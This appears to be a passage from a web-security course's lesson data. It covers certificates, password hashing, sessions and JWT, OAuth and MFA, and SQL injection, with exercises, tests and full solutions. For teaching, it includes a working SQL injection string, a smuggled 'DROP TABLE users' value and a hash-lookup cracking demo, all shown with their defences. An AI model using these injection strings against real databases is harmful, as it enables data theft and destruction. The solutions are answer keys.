        prompt: 'Each certificate is `(name, not_after)` with `not_after` a `date`. Return the sorted names of certificates that are **already expired** or expire within `days` days of `today` (inclusive).',
        starter: `from datetime import date, timedelta

def expiring_soon(certs, today, days):
    # your code here
    pass`,
        tests: `from datetime import date
C = [("a.example", date(2028, 1, 30)), ("b.example", date(2027, 12, 10)), ("c.example", date(2027, 11, 30)), ("d.example", date(2027, 12, 31))]
assert expiring_soon(C, date(2027, 12, 1), 30) == ["b.example", "c.example", "d.example"]
assert expiring_soon(C, date(2027, 12, 1), 5) == ["c.example"]
assert expiring_soon([], date(2027, 12, 1), 30) == []`,
        hint: 'A certificate needs renewal when `not_after <= today + timedelta(days=days)`.',
        solution: `from datetime import date, timedelta

def expiring_soon(certs, today, days):
    limit = today + timedelta(days=days)
    return sorted(name for name, not_after in certs if not_after <= limit)`,
      },
      {
        type: 'exercise',
        id: 'check-chain',
        title: 'Follow the chain',
        prompt: '`chain` is a list of certificates from the site up, each a dict with `subject` and `issuer`. Return `True` when each certificate’s `issuer` is the `subject` of the next one, and the last `issuer` is in the set `roots`.',
        starter: `def check_chain(chain, roots):
    # your code here
    pass`,
        tests: `CHAIN = [{"subject": "shop.example", "issuer": "R11"}, {"subject": "R11", "issuer": "ISRG Root X1"}]
assert check_chain(CHAIN, {"ISRG Root X1"}) is True
assert check_chain(CHAIN, {"Other Root"}) is False
assert check_chain([{"subject": "shop.example", "issuer": "R11"}, {"subject": "R10", "issuer": "ISRG Root X1"}], {"ISRG Root X1"}) is False
assert check_chain([{"subject": "self.example", "issuer": "self.example"}], {"ISRG Root X1"}) is False`,
        hint: 'Loop over neighbours with `zip(chain, chain[1:])`, then check `chain[-1]["issuer"] in roots`.',
        solution: `def check_chain(chain, roots):
    for cert, parent in zip(chain, chain[1:]):
        if cert["issuer"] != parent["subject"]:
            return False
    return chain[-1]["issuer"] in roots`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Why can everyone check a signature but only one party create it?', answer: 'It is made with the private key, which only the owner has, and checked with the public key, which anyone can have.' },
          { question: 'A site suddenly shows a browser warning for all users, and nothing in the code changed. What do you check first?', answer: 'The certificate dates: an expired certificate is a classic outage. Automate renewal and alert before the expiry date.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'NIST glossary: Digital signature', url: 'https://csrc.nist.gov/glossary/term/digital_signature' },
      { label: 'Let’s Encrypt FAQ: certificate lifetime', url: 'https://letsencrypt.org/docs/faq/' },
      { label: 'Let’s Encrypt: lifetimes go from 90 to 45 days', url: 'https://letsencrypt.org/2025/12/02/from-90-to-45' },
      { label: 'cryptography docs: Ed25519 signing', url: 'https://cryptography.io/en/latest/hazmat/primitives/asymmetric/ed25519/' },
    ],
  },
  {
    id: 'cyber-passwords',
    title: 'Storing passwords safely',
    summary:
      'Databases leak, so store passwords in a way that a leak does not reveal them. Learn why plain text, encryption and fast hashes all fail, how a salt and a slow hash (Argon2id, scrypt, bcrypt, PBKDF2) protect users, and which password rules NIST actually recommends.',
    minutes: 45,
    videos: [{ label: 'Computerphile: How NOT to Store Passwords!', url: 'https://www.youtube.com/watch?v=8ZtInClXe1Q' }],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Never store the password itself',
          'Plan for the day your database leaks. If passwords are in plain text, every account is gone, and on other sites too, because people reuse passwords. Encrypting them is not enough: whoever steals the key can decrypt all of them. Store only a [[password hashing|password hash]]: at login you hash what the user typed and compare.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Fast hashes are the wrong tool',
          'SHA-256 is built to be fast, which helps attackers. They hash a list of common passwords once and look up every leaked hash in that table, a [[rainbow table|lookup table]]. Two users with the same password also get the same hash, so cracking one cracks both.',
        ),
      },
      {
        type: 'code',
        id: 'lookup-table',
        caption: 'A table of common passwords, built once, cracks every unsalted SHA-256 hash of those passwords in any leak.',
        code: `import hashlib

common = ["123456", "password", "qwerty", "iloveyou"]
table = {hashlib.sha256(p.encode()).hexdigest(): p for p in common}   # built once, reused on every leak

leak = {"an": hashlib.sha256(b"qwerty").hexdigest(), "binh": hashlib.sha256(b"tea-kettle-on-mars-77").hexdigest()}
for user, stored in leak.items():
    print(user, table.get(stored, "not found"))
# an qwerty
# binh not found`,
      },
      {
        type: 'text',
        md: md(
          '## Salt: same password, different hash',
          'A [[salt]] is a random value, different for every user, mixed into the hash and stored next to it. It is not secret. Because every user has a different salt, a precomputed table is useless and two users with the same password get different hashes, so the attacker has to attack each account on its own.',
        ),
      },
      {
        type: 'code',
        id: 'salted-hash',
        caption: 'PBKDF2 from the standard library, with OWASP’s 600,000 iterations. Each call takes a noticeable moment on purpose.',
        code: `import hashlib
import secrets

def hash_password(password, salt):
    return hashlib.pbkdf2_hmac("sha256", password.encode(), salt, 600_000).hex()

salt_an = secrets.token_bytes(16)
salt_binh = secrets.token_bytes(16)
print(hash_password("qwerty", salt_an) == hash_password("qwerty", salt_binh))   # False
print(hash_password("qwerty", salt_an) == hash_password("qwerty", salt_an))     # True`,
      },
      {
        type: 'text',
        md: md(
          '## Slow on purpose',
          'A password hash should be **slow and costly**: a user logs in once and waits a fraction of a second, but an attacker who wants billions of guesses has to pay that price billions of times. OWASP recommends **Argon2id** (at least 19 MiB of memory, 2 iterations), then scrypt, bcrypt for old systems, or PBKDF2-HMAC-SHA256 with 600,000 iterations when FIPS rules apply. Store the settings with the hash, so you can make them stronger later.',
        ),
      },
      {
        type: 'code',
        id: 'password-record',
        caption: 'Store the algorithm, the cost, the salt and the hash together. Django stores passwords in a format like this.',
        code: `import hashlib
import hmac
import secrets

ITERATIONS = 600_000

def make_record(password):
    salt = secrets.token_bytes(16)
    digest = hashlib.pbkdf2_hmac("sha256", password.encode(), salt, ITERATIONS)
    return f"pbkdf2_sha256\${ITERATIONS}\${salt.hex()}\${digest.hex()}"

def check_password(password, record):
    _, iterations, salt, digest = record.split("$")
    test = hashlib.pbkdf2_hmac("sha256", password.encode(), bytes.fromhex(salt), int(iterations))
    return hmac.compare_digest(test.hex(), digest)

record = make_record("correct horse battery staple")
print(record.split("$")[:2])                                   # ['pbkdf2_sha256', '600000']
print(check_password("correct horse battery staple", record))  # True
print(check_password("Correct horse battery staple", record))  # False`,
      },
      {
        type: 'text',
        md: md(
          '## Rules for the password itself',
          'NIST SP 800-63B (2025) turned old habits around. Ask for **at least 15 characters** when the password is the only factor (8 with MFA) and allow at least 64. **No** rules like “one digit and one symbol”, and **no** forced change every 90 days. Instead, reject passwords that are on a list of common or leaked passwords, and force a change only when there is a sign of a leak.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**PHP**: `password_hash($pw, PASSWORD_ARGON2ID)` and `password_verify`, built in. **Java**: Spring Security’s `Argon2PasswordEncoder` or `BCryptPasswordEncoder`. **Node.js**: `crypto.scrypt` built in, or the `argon2` / `bcrypt` packages. **Go**: `golang.org/x/crypto/argon2` and `bcrypt`. **Python**: `hashlib.scrypt` and `hashlib.pbkdf2_hmac` in the standard library; Argon2id needs the `argon2-cffi` package.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“Our user table leaked. How bad is it?” It depends on how passwords were stored. Plain text or a fast hash like SHA-256: assume most are cracked, force resets and warn users. A salted, slow hash like Argon2id: each guess is expensive, so strong passwords stay safe, but weak ones can still fall; reset them and check for logins with leaked passwords.',
      },
      {
        type: 'exercise',
        id: 'password-policy',
        title: 'A NIST-style password check',
        prompt: 'Return a list of problems with a new password, in this order: `"too short"` (fewer than 15 characters), `"too common"` (its lowercase form is in `blocklist`), `"contains username"` (the lowercase `username` appears in the lowercase password). Return `[]` when it is fine. Do not add any other rules.',
        starter: `def password_problems(password, username, blocklist):
    # your code here
    pass`,
        tests: `BL = {"password", "qwerty123", "iloveyou", "passwordpassword"}
assert password_problems("tea-kettle-on-mars", "an", BL) == []
assert password_problems("qwerty123", "an", BL) == ["too short", "too common"]
assert password_problems("PasswordPassword", "binh", BL) == ["too common"]
assert password_problems("binh-likes-green-tea", "Binh", BL) == ["contains username"]
assert password_problems("Binh2", "binh", BL) == ["too short", "contains username"]`,
        hint: 'Build a list and append each problem with three separate `if` checks. Compare with `password.lower()` and `username.lower()`.',
        solution: `def password_problems(password, username, blocklist):
    problems = []
    if len(password) < 15:
        problems.append("too short")
    if password.lower() in blocklist:
        problems.append("too common")
    if username.lower() in password.lower():
        problems.append("contains username")
    return problems`,
      },
      {
        type: 'exercise',
        id: 'needs-rehash',
        title: 'Upgrade old hashes',
        prompt: 'Records look like `"pbkdf2_sha256$<iterations>$<salt>$<hash>"`, or `"sha256$$<salt>$<hash>"` for an old system. Return `True` when a record should be hashed again at the next login: the algorithm is not `"pbkdf2_sha256"`, or its iterations are below `current`.',
        starter: `def needs_rehash(record, current):
    # your code here
    pass`,
        tests: `assert needs_rehash("pbkdf2_sha256$600000$ab$cd", 600_000) is False
assert needs_rehash("pbkdf2_sha256$260000$ab$cd", 600_000) is True
assert needs_rehash("sha256$$ab$cd", 600_000) is True
assert needs_rehash("pbkdf2_sha256$900000$ab$cd", 600_000) is False`,
        hint: 'Split on `"$"`. Check the algorithm first, so you never call `int("")` on the old format.',
        solution: `def needs_rehash(record, current):
    algorithm, iterations, _, _ = record.split("$")
    return algorithm != "pbkdf2_sha256" or int(iterations) < current`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Why does every user get their own random salt?', answer: 'So a precomputed table is useless and two users with the same password get different hashes; the attacker must attack each account separately.' },
          { question: 'Why is SHA-256 a bad choice for passwords but a good one for checking downloads?', answer: 'It is fast. Speed is fine for checking files, but for passwords it lets attackers try a huge number of guesses. Passwords need a slow hash like Argon2id.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP: Password Storage Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html' },
      { label: 'NIST SP 800-63B: Passwords', url: 'https://pages.nist.gov/800-63-4/sp800-63b.html#password' },
      { label: 'Python docs: hashlib.pbkdf2_hmac and scrypt', url: 'https://docs.python.org/3/library/hashlib.html#key-derivation' },
      { label: 'Have I Been Pwned: Pwned Passwords', url: 'https://haveibeenpwned.com/Passwords' },
    ],
  },
  {
    id: 'cyber-sessions-jwt',
    title: 'Sessions and JWT',
    summary:
      'After login, the app must remember who you are on every request. Learn the two ways to do it, a random session id kept on the server or a signed token like a JWT, the cookie settings that protect them, and the checks that stop forged or expired tokens.',
    minutes: 50,
    videos: [
      { label: 'ByteByteGo: Session vs JWT', url: 'https://www.youtube.com/watch?v=fyTxwIa-1U0' },
      { label: 'Web Dev Simplified: What Is JWT', url: 'https://www.youtube.com/watch?v=7Q17ubqLfaM' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Remembering who logged in',
          'HTTP is [[stateless]]: every request starts from zero. So after a correct password the server gives the browser something to send back each time. There are two styles: a [[session]], a random id that points to data kept on the server, or a signed token like a [[jwt|JWT]] that carries the data itself.',
        ),
      },
      {
        type: 'code',
        id: 'session-store',
        caption: 'A session id is just a long random value. It means nothing alone; the server looks it up.',
        code: `import secrets

sessions = {}

def log_in(user):
    session_id = secrets.token_urlsafe(32)      # 32 random bytes, far more than 64 bits
    sessions[session_id] = {"user": user}
    return session_id

sid = log_in("an")
print(len(sid), sessions[sid])     # 43 {'user': 'an'}
print(sessions.get("guess-123"))   # None: a made-up id finds nobody
del sessions[sid]                  # log out: the server forgets it
print(len(sessions))               # 0`,
      },
      {
        type: 'text',
        md: md(
          '## Protect the cookie',
          'The session id usually travels in a [[cookie]]: `Set-Cookie: session=…; HttpOnly; Secure; SameSite=Lax; Path=/`. **HttpOnly**: JavaScript cannot read it, so an injected script cannot steal it. **Secure**: only sent over HTTPS. **SameSite**: not sent with most requests from other sites (more in Module 4). And give the user a **new** session id right after login, or an attacker who planted an id before login takes over the account ([[session fixation]]).',
        ),
      },
      {
        type: 'text',
        md: md(
          '## JWT: a signed note',
          'A JWT has three parts joined by dots: **header.payload.signature**, each in base64url. The payload holds claims like `sub` (the user) and `exp` (expiry time). It is **signed, not encrypted**: anyone who has the token can read the payload, so never put secrets in it. The signature only proves that nobody changed it.',
        ),
      },
      {
        type: 'code',
        id: 'make-jwt',
        caption: 'An HS256 JWT built with the standard library: the signature is an HMAC, as in Module 2. Reading the payload needs no key.',
        code: `import base64
import hashlib
import hmac
import json

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

secret = b"server-only-secret"
header = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
payload = b64url(json.dumps({"sub": "user-42", "role": "viewer", "exp": 1798761600}).encode())
signature = b64url(hmac.new(secret, f"{header}.{payload}".encode(), hashlib.sha256).digest())
token = f"{header}.{payload}.{signature}"
print(token.count("."))   # 2

middle = token.split(".")[1]
print(json.loads(base64.urlsafe_b64decode(middle + "=" * (-len(middle) % 4))))
# {'sub': 'user-42', 'role': 'viewer', 'exp': 1798761600}`,
      },
      {
        type: 'text',
        md: md(
          '## Check before you trust',
          'On every request, the server checks the signature, accepts **only** the algorithm it expects (attackers have changed `alg` to `"none"` and some libraries accepted it), and rejects tokens whose `exp` has passed. Only then does it read the claims.',
        ),
      },
      {
        type: 'code',
        id: 'verify-jwt',
        caption: 'A user who changes their role to admin cannot make a matching signature without the secret.',
        code: `import base64
import hashlib
import hmac
import json

SECRET = b"server-only-secret"

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def unb64url(text):
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))

def sign(claims):
    head = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    body = b64url(json.dumps(claims).encode())
    sig = b64url(hmac.new(SECRET, f"{head}.{body}".encode(), hashlib.sha256).digest())
    return f"{head}.{body}.{sig}"

def verify(token, now):
    head, body, sig = token.split(".")
    if json.loads(unb64url(head)).get("alg") != "HS256":
        return None                                    # never trust "none" or a surprise algorithm
    expected = b64url(hmac.new(SECRET, f"{head}.{body}".encode(), hashlib.sha256).digest())
    if not hmac.compare_digest(expected, sig):
        return None
    claims = json.loads(unb64url(body))
    return claims if claims["exp"] > now else None

token = sign({"sub": "user-42", "role": "viewer", "exp": 1000})
print(verify(token, now=900))      # {'sub': 'user-42', 'role': 'viewer', 'exp': 1000}
print(verify(token, now=1200))     # None: expired

head, body, sig = token.split(".")
forged_body = b64url(json.dumps({"sub": "user-42", "role": "admin", "exp": 1000}).encode())
print(verify(f"{head}.{forged_body}.{sig}", now=900))   # None: signature does not match`,
      },
      {
        type: 'text',
        md: md(
          '## Sessions or JWT?',
          'A session is easy to end: delete it on the server and the user is logged out everywhere. A JWT can be checked by any service without a database call, which helps with many services, but it stays valid until `exp`. So JWTs get a **short** life (minutes) plus a refresh token that the server can cancel. For a normal web app, a server session in an HttpOnly cookie is the simple, safe default.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Node.js**: `express-session` for sessions; `jsonwebtoken` with `jwt.verify(token, key, { algorithms: ["HS256"] })`. **Java**: Spring Session, and the `jjwt` library. **Go**: `golang-jwt/jwt`. **Python**: Flask and Django have sessions built in; PyJWT’s `jwt.decode(token, key, algorithms=["HS256"])` makes you name the allowed algorithms. Always pass that list, in every language.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“Where would you store the token in a web app?” In an `HttpOnly; Secure; SameSite` cookie, not in `localStorage`, because any script that runs on the page (for example through XSS) can read `localStorage`. Keep tokens short-lived, give a new session id after login, and make logout delete the session on the server.',
      },
      {
        type: 'exercise',
        id: 'cookie-problems',
        title: 'Check a Set-Cookie header',
        prompt: '`header` is a `Set-Cookie` value like `"session=abc; HttpOnly; Path=/"`. Return the sorted list of attributes that are **missing** from `["HttpOnly", "SameSite", "Secure"]`. Attribute names are not case-sensitive, and `SameSite` has a value (`SameSite=Lax`).',
        starter: `def cookie_problems(header):
    # your code here
    pass`,
        tests: `assert cookie_problems("session=abc; HttpOnly; Secure; SameSite=Lax; Path=/") == []
assert cookie_problems("session=abc; Path=/") == ["HttpOnly", "SameSite", "Secure"]
assert cookie_problems("session=abc; secure; httponly") == ["SameSite"]
assert cookie_problems("session=abc; samesite=Strict") == ["HttpOnly", "Secure"]`,
        hint: 'Split on `";"`, skip the first part (`name=value`), and keep the lowercase name before any `"="`.',
        solution: `def cookie_problems(header):
    names = {part.split("=")[0].strip().lower() for part in header.split(";")[1:]}
    return [flag for flag in ["HttpOnly", "SameSite", "Secure"] if flag.lower() not in names]`,
      },
      {
        type: 'exercise',
        id: 'claims-check',
        title: 'Check the claims',
        prompt: 'The signature is already checked. Return `True` only when `claims` has an `exp` greater than `now`, its `iss` equals `issuer`, and `audience` is its `aud`. Missing claims mean `False`.',
        starter: `def claims_ok(claims, issuer, audience, now):
    # your code here
    pass`,
        tests: `C = {"sub": "u1", "iss": "https://login.example", "aud": "shop-api", "exp": 2000}
assert claims_ok(C, "https://login.example", "shop-api", 1000) is True
assert claims_ok(C, "https://login.example", "shop-api", 2000) is False
assert claims_ok(C, "https://evil.example", "shop-api", 1000) is False
assert claims_ok(C, "https://login.example", "admin-api", 1000) is False
assert claims_ok({"sub": "u1"}, "https://login.example", "shop-api", 1000) is False`,
        hint: 'Use `claims.get(...)`, and compare `exp` only when it is not `None`.',
        solution: `def claims_ok(claims, issuer, audience, now):
    exp = claims.get("exp")
    return exp is not None and exp > now and claims.get("iss") == issuer and claims.get("aud") == audience`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Can a user read the payload of their own JWT without the secret?', answer: 'Yes. It is only base64url, not encrypted. The secret is needed to make a valid signature, not to read the claims.' },
          { question: 'A phone with a logged-in app is stolen. Why is it easier to cut off with server sessions than with a long-lived JWT?', answer: 'You delete the session on the server and it stops working at once. A JWT stays valid until it expires, unless you add a deny list or keep it short-lived.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP: Session Management Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html' },
      { label: 'MDN: Set-Cookie', url: 'https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie' },
      { label: 'jwt.io: Introduction to JSON Web Tokens', url: 'https://www.jwt.io/introduction' },
      { label: 'RFC 8725: JWT Best Current Practices', url: 'https://www.rfc-editor.org/rfc/rfc8725' },
    ],
  },
  {
    id: 'cyber-oauth',
    title: 'OAuth 2.0, OpenID Connect and MFA',
    summary:
      '“Log in with Google” and “Allow this app to see your calendar” both run on OAuth 2.0 and OpenID Connect. Learn who does what, the authorization code flow with PKCE, the mistakes that leak tokens, and how a second factor (MFA) and passkeys stop stolen passwords.',
    minutes: 50,
    videos: [
      { label: 'OktaDev: OAuth 2.0 and OpenID Connect (in plain English)', url: 'https://www.youtube.com/watch?v=996OiexHze0' },
      { label: 'ByteByteGo: OAuth 2 Explained In Simple Terms', url: 'https://www.youtube.com/watch?v=ZV5yTm4pT8g' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Who does what',
          'Four parties: the **user**, the **app** (client), the **authorization server** (Google’s login) and the **API** that holds the data. [[oauth|OAuth 2.0]] is about **access**: the app gets an access token limited by **scopes**, like `calendar.read`, without ever seeing the user’s password. [[openid connect|OpenID Connect]] adds **identity**: an ID token, a JWT that says who the user is.',
        ),
      },
      {
        type: 'diagram',
        caption: 'The authorization code flow. The password only goes to the authorization server, and the tokens go to the app’s server, not the address bar.',
        mermaid: `flowchart TD
  A["1. User clicks Log in with Google"] --> B["2. App sends the browser to the login page with client_id, scope, state and code_challenge"]
  B --> C["3. User logs in and agrees, at Google only"]
  C --> D["4. Google sends the browser back to the redirect URI with a short-lived code and the same state"]
  D --> E["5. App server checks state, then sends code + code_verifier to Google"]
  E --> F["6. Google returns an access token and an ID token"]`,
      },
      {
        type: 'text',
        md: md(
          '## State and PKCE stop stolen codes',
          'The app sends a random `state` and checks it comes back unchanged, so an attacker cannot push their own login into your session. With [[pkce|PKCE]] the app keeps a random **code verifier** and sends only its SHA-256 (the code challenge). A thief who catches the code cannot use it without the verifier.',
        ),
      },
      {
        type: 'code',
        id: 'pkce',
        caption: 'The S256 method from RFC 7636, with the RFC’s own example verifier. The output must match the RFC.',
        code: `import base64
import hashlib

verifier = "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"    # random, kept secret by the app
challenge = base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).rstrip(b"=").decode()
print(challenge)   # E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM`,
      },
      {
        type: 'text',
        md: md(
          '## Mistakes that leak tokens',
          'Do not use the old **implicit flow** (`response_type=token`): it puts the token in the URL. Register **exact** redirect URIs, so a code cannot be sent to an attacker’s page. Ask for the **smallest** scopes you need. Check the ID token like any JWT: signature, `iss`, `aud` equal to your client id, and `exp`.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## MFA: more than a password',
          '[[mfa|MFA]] asks for two different kinds of proof: something you **know** (password), something you **have** (phone, security key), something you **are** (fingerprint). A stolen password alone is then not enough. Authenticator apps use [[totp|TOTP]]: a 6-digit code made from a shared secret and the current 30-second window.',
        ),
      },
      {
        type: 'code',
        id: 'totp',
        caption: 'TOTP from RFC 6238 with the standard library. The secret and times are the RFC’s test values, so the codes must match its table.',
        code: `import hashlib
import hmac
import struct

def totp(secret, unix_time, digits=8, step=30):
    counter = struct.pack(">Q", unix_time // step)
    mac = hmac.new(secret, counter, hashlib.sha1).digest()
    offset = mac[-1] & 0x0F
    number = int.from_bytes(mac[offset:offset + 4], "big") & 0x7FFFFFFF
    return str(number % 10 ** digits).zfill(digits)

secret = b"12345678901234567890"
print(totp(secret, 59))             # 94287082
print(totp(secret, 1111111109))     # 07081804
print(totp(secret, 59, digits=6))   # 287082`,
      },
      {
        type: 'text',
        md: md(
          '## Not all second factors are equal',
          '**SMS** codes are weak: attackers move a phone number to their own SIM (SIM swap). TOTP codes are better, but a fake login page can ask for the code and use it at once. [[passkey|Passkeys]] and security keys (WebAuthn/FIDO2) are **phishing-resistant**: the key is tied to the real domain, so it simply does not work on a fake site.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Java**: Spring Security OAuth2 Client handles the whole flow. **Node.js**: `openid-client` or Passport strategies. **Go**: `golang.org/x/oauth2`, with `go-oidc` for ID tokens. **Python**: Authlib. In every language, use a certified library for the flow and the token checks instead of writing them by hand; the code above is only to see how it works.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“Add Log in with Google to our web app. What do you check?” Use the authorization code flow with PKCE and a random `state`, exact redirect URIs, the smallest scopes, and do the code exchange on the server. Verify the ID token’s signature, `iss`, `aud` and `exp`, then link the account by the stable `sub`, not by the email address.',
      },
      {
        type: 'exercise',
        id: 'check-callback',
        title: 'Handle the redirect back',
        prompt: '`params` is the query of the redirect, as a dict. Return the `code` when there is no `error`, a `code` is present, and `state` equals `saved_state`. Otherwise return `None`.',
        starter: `def check_callback(params, saved_state):
    # your code here
    pass`,
        tests: `assert check_callback({"code": "c1", "state": "s9"}, "s9") == "c1"
assert check_callback({"code": "c1", "state": "zz"}, "s9") is None
assert check_callback({"error": "access_denied", "state": "s9"}, "s9") is None
assert check_callback({"state": "s9"}, "s9") is None
assert check_callback({"code": "c1"}, "s9") is None`,
        hint: 'Check `"error" in params` first, then compare `params.get("state")` with `saved_state`.',
        solution: `def check_callback(params, saved_state):
    if "error" in params or params.get("state") != saved_state:
        return None
    return params.get("code")`,
      },
      {
        type: 'exercise',
        id: 'mfa-strength',
        title: 'Rank the second factors',
        prompt: 'Return the user’s factors sorted from strongest to weakest by this order: `"passkey"`, `"security key"`, `"totp"`, `"push"`, `"sms"`. Ignore unknown factors.',
        starter: `RANK = ["passkey", "security key", "totp", "push", "sms"]

def strongest_first(factors):
    # your code here
    pass`,
        tests: `assert strongest_first(["sms", "totp"]) == ["totp", "sms"]
assert strongest_first(["push", "passkey", "sms", "security key"]) == ["passkey", "security key", "push", "sms"]
assert strongest_first(["email", "sms"]) == ["sms"]
assert strongest_first([]) == []`,
        hint: 'Keep only factors in `RANK`, then `sorted(..., key=RANK.index)`.',
        solution: `RANK = ["passkey", "security key", "totp", "push", "sms"]

def strongest_first(factors):
    return sorted((f for f in factors if f in RANK), key=RANK.index)`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'What does OpenID Connect add on top of OAuth 2.0?', answer: 'Identity: an ID token (a JWT) that tells the app who the user is. OAuth alone only gives an access token for an API.' },
          { question: 'Why do passkeys stop phishing when TOTP codes do not?', answer: 'A passkey is tied to the real domain and does not work on a fake one. A TOTP code is just digits the user can type into a fake page.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP: OAuth 2.0 Protocol Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/OAuth2_Cheat_Sheet.html' },
      { label: 'OpenID: How OpenID Connect works', url: 'https://openid.net/developers/how-connect-works/' },
      { label: 'RFC 7636: PKCE', url: 'https://www.rfc-editor.org/rfc/rfc7636' },
      { label: 'OWASP: Multifactor Authentication Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Multifactor_Authentication_Cheat_Sheet.html' },
    ],
  },
  {
    id: 'cyber-injection',
    title: 'SQL injection and input handling',
    summary:
      'Injection happens when user data is glued into code, so the data becomes code. Learn how SQL injection works, why parameterized queries stop it, what to do for names that cannot be parameters, and how to handle input safely at the edge of your system.',
    minutes: 45,
    videos: [{ label: 'Computerphile: Running an SQL Injection Attack', url: 'https://www.youtube.com/watch?v=ciNHn38EyRc' }],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Data that turns into code',
          '[[injection|Injection]] happens when a program builds code (SQL, a shell command, HTML) by gluing in text from a user. If the text contains the language’s own symbols, like a quote, the user is now writing part of your code. OWASP’s Top 10:2025 lists Injection as A05.',
        ),
      },
      {
        type: 'code',
        id: 'sql-injection',
        caption: 'The quote in the input closes the string, and OR \'1\'=\'1\' is true for every row. sqlite3 is in the standard library.',
        code: `import sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users (name TEXT, password_hash TEXT)")
db.executemany("INSERT INTO users VALUES (?, ?)", [("an", "h1"), ("binh", "h2"), ("admin", "h3")])

name = "x' OR '1'='1"                                       # typed into the login form
query = f"SELECT name FROM users WHERE name = '{name}'"     # DANGER: data glued into code
print(query)
print(db.execute(query).fetchall())
# SELECT name FROM users WHERE name = 'x' OR '1'='1'
# [('an',), ('binh',), ('admin',)]`,
      },
      {
        type: 'text',
        md: md(
          '## The fix: parameterized queries',
          'A [[parameterized query]] sends the SQL and the values **separately**. The database reads the SQL first, then treats each value only as data, so a quote is just a character in a name. This is the main defense, and every database library has it: `?` in sqlite3, `%s` in psycopg, `$1` in PostgreSQL drivers.',
        ),
      },
      {
        type: 'code',
        id: 'parameterized',
        caption: 'The same attack text now matches nobody, because no user is called x\' OR \'1\'=\'1.',
        code: `import sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users (name TEXT, password_hash TEXT)")
db.executemany("INSERT INTO users VALUES (?, ?)", [("an", "h1"), ("binh", "h2"), ("admin", "h3")])

name = "x' OR '1'='1"
rows = db.execute("SELECT name FROM users WHERE name = ?", (name,)).fetchall()
print(rows)                                                            # []
print(db.execute("SELECT name FROM users WHERE name = ?", ("an",)).fetchall())   # [('an',)]`,
      },
      {
        type: 'text',
        md: md(
          '## Names cannot be parameters',
          'Placeholders work for **values**, not for table or column names or keywords like `ASC`. When a user picks a sort column, compare it with a fixed [[allow list]] and refuse anything else. ORMs use parameters for you, but raw SQL helpers inside them (like `.raw()` or `text()`) are back to string building.',
        ),
      },
      {
        type: 'code',
        id: 'allow-list',
        caption: 'Only names from the list can reach the SQL text.',
        code: `SORTABLE = {"name", "price", "created_at"}

def order_by(column, descending=False):
    if column not in SORTABLE:                  # names cannot be parameters, so allow-list them
        raise ValueError(f"cannot sort by {column!r}")
    return f"ORDER BY {column} {'DESC' if descending else 'ASC'}"

print(order_by("price", descending=True))      # ORDER BY price DESC
try:
    order_by("price; DROP TABLE users")
except ValueError as error:
    print(error)                                # cannot sort by 'price; DROP TABLE users'`,
      },
      {
        type: 'text',
        md: md(
          '## Handling input at the edge',
          '**Validate** input where it enters: type, length, format, and an allow list when the choices are known (a country code, a page size from 1 to 100). Validation reduces surprises but does not replace parameters. The same rule covers shell commands: pass a **list** of arguments (`subprocess.run(["convert", name, "out.png"])`), never a string with `shell=True`. And give the app’s database user only the rights it needs, so a mistake cannot drop tables.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Java**: `PreparedStatement` with `?` and `setString`. **Node.js**: `pool.query("SELECT ... WHERE id = $1", [id])` in `pg`. **Go**: `db.Query("SELECT ... WHERE id = ?", id)`. **PHP**: PDO `prepare` and `execute`. The trap is the same everywhere: template strings, `+` or `.format()` inside SQL.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“How do you prevent SQL injection?” Parameterized queries for every value, an allow list for names like sort columns, input validation at the edge as an extra layer, and a database account with least privilege. Never try to escape quotes by hand.',
      },
      {
        type: 'exercise',
        id: 'find-user',
        title: 'A safe lookup',
        prompt: '`db` is an sqlite3 connection with a table `users(name, email)`. Return the email of the user called `name`, or `None` when there is no such user. Use a `?` placeholder.',
        starter: `def find_email(db, name):
    # your code here
    pass`,
        tests: `import sqlite3
db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users (name TEXT, email TEXT)")
db.executemany("INSERT INTO users VALUES (?, ?)", [("an", "an@shop.example"), ("o'neil", "on@shop.example")])
assert find_email(db, "an") == "an@shop.example"
assert find_email(db, "o'neil") == "on@shop.example"
assert find_email(db, "x' OR '1'='1") is None
assert find_email(db, "chi") is None`,
